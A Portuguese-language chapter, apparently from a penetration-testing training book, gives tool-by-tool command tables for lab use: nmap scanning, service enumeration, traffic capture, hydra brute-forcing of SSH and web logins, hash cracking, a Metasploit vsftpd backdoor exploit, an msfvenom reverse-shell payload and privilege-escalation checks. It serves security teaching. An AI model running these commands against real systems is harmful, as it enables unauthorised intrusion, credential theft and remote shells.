# Receituário por ferramenta

Este capítulo é de consulta rápida. Em vez de teoria, ele responde direto: "com esta ferramenta, como eu faço tal coisa?". Cada receita tem o comando e uma linha do que ele faz. Os capítulos da Parte 3 explicam o porquê; aqui está o como.

> Use tudo isto só no seu laboratório ou em alvos feitos para treino. Troque os endereços de exemplo (`10.0.2.x`) pelos da sua rede de teste.

## nmap — descoberta e portas

| Quero… | Comando |
| --- | --- |
| Ver quais máquinas estão ligadas | `nmap -sn 10.0.2.0/24` |
| Varredura rápida das portas comuns | `nmap 10.0.2.15` |
| Todas as 65535 portas | `nmap -p- 10.0.2.15` |
| Descobrir serviço e versão | `nmap -sV 10.0.2.15` |
| Serviço, versão e sistema | `nmap -A 10.0.2.15` |
| Rodar scripts de reconhecimento | `nmap -sC 10.0.2.15` |
| Salvar em todos os formatos | `nmap -A -oA recon 10.0.2.15` |
| Varredura mais discreta (SYN) | `sudo nmap -sS 10.0.2.15` |

## Enumeração por serviço

| Serviço | Quero… | Comando |
| --- | --- | --- |
| FTP | Testar login anônimo | `ftp 10.0.2.15` (usuário `anonymous`) |
| SSH | Ver a versão | `nc 10.0.2.15 22` |
| SMB | Listar compartilhamentos | `smbclient -L //10.0.2.15 -N` |
| SMB | Enumerar usuários e shares | `enum4linux -a 10.0.2.15` |
| NFS | Ver pastas exportadas | `showmount -e 10.0.2.15` |
| SNMP | Ler tudo (comunidade public) | `snmpwalk -v2c -c public 10.0.2.15` |
| HTTP | Descobrir a tecnologia do site | `whatweb http://10.0.2.15` |
| HTTP | Procurar pastas e arquivos | `gobuster dir -u http://10.0.2.15 -w /usr/share/wordlists/dirb/common.txt` |

## tcpdump e Wireshark — tráfego

| Quero… | Comando |
| --- | --- |
| Capturar na interface certa | `sudo tcpdump -i eth0` |
| Só a porta 80, mostrando o conteúdo | `sudo tcpdump -i eth0 -A port 80` |
| Salvar num arquivo para abrir depois | `sudo tcpdump -i eth0 -w captura.pcap` |
| Ler um arquivo salvo | `tcpdump -r captura.pcap` |
| Abrir no Wireshark | `wireshark captura.pcap` |

No Wireshark, o filtro de exibição mais útil é `http` para ver só requisições web, e **clicar com o botão direito → Seguir → Fluxo TCP** para ver uma conversa inteira.

## Senhas — hydra, John e hashcat

| Quero… | Comando |
| --- | --- |
| Testar senhas de SSH (online) | `hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://10.0.2.15` |
| Testar login de um formulário web | `hydra -l admin -P senhas.txt 10.0.2.15 http-post-form "/login:user=^USER^&pass=^PASS^:inválido"` |
| Descobrir o tipo de um hash | `hashid '$1$xyz...'` |
| Quebrar hashes com o John | `john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt` |
| Ver o que o John já achou | `john --show hashes.txt` |
| Quebrar MD5 com hashcat | `hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt` |

> A `rockyou.txt` vem compactada. Libere uma vez com `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`.

## Metasploit — exploração

| Quero… | Comando (no `msfconsole`) |
| --- | --- |
| Procurar um exploit | `search vsftpd` |
| Escolher um módulo | `use exploit/unix/ftp/vsftpd_234_backdoor` |
| Ver o que preciso preencher | `show options` |
| Definir o alvo | `set RHOSTS 10.0.2.15` |
| Disparar | `run` |
| Listar sessões abertas | `sessions -l` |
| Voltar para uma sessão | `sessions -i 1` |
| Criar um payload em arquivo | `msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.2.4 LPORT=4444 -f elf -o shell` |

## Pós-exploração rápida

| Quero… | Comando |
| --- | --- |
| Saber quem eu sou | `id` |
| Procurar binários com SUID | `find / -perm -4000 -type f 2>/dev/null` |
| Ver o que posso rodar como root | `sudo -l` |
| Ver a versão do kernel | `uname -a` |
| Rodar o LinPEAS | `./linpeas.sh` |

## Onde ficam as wordlists

| Lista | Caminho |
| --- | --- |
| rockyou (senhas) | `/usr/share/wordlists/rockyou.txt` |
| dirb common (web) | `/usr/share/wordlists/dirb/common.txt` |
| dirbuster | `/usr/share/wordlists/dirbuster/` |
| seclists (se instalada) | `/usr/share/seclists/` |

Para praticar cada uma dessas receitas do começo ao fim, vá para a Parte 5 · Exercícios.
